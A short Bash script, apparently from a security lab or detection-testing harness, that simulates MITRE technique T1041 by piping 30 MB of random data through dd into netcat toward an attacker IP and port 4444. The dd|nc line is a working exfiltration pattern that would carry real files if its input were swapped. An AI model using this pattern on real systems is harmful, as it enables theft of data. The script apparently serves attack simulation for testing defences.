#!/usr/bin/env bash
# T-13 (T1041): exfiltración de 30 MB por dd|nc. LITERAL
# (docs/bitacora.md:1125, evidencias/rendimiento/rafaga.sh). El listener
# nc en el atacante debe estar levantado antes de lanzar este script
# (run.sh, Task 12, lo gestiona).
set -euo pipefail
source /vagrant-attacks/lib.sh
OBJETIVO="${1:?uso: T-13.sh <ip-atacante> [puerto]}"
PUERTO="${2:-4444}"
guardar_destino "$OBJETIVO"

echo "t_attack=$(date -u -Is)"
dd if=/dev/urandom bs=1M count=30 2>/dev/null | nc -N "$OBJETIVO" "$PUERTO"
echo "fin=$(date -u -Is)"
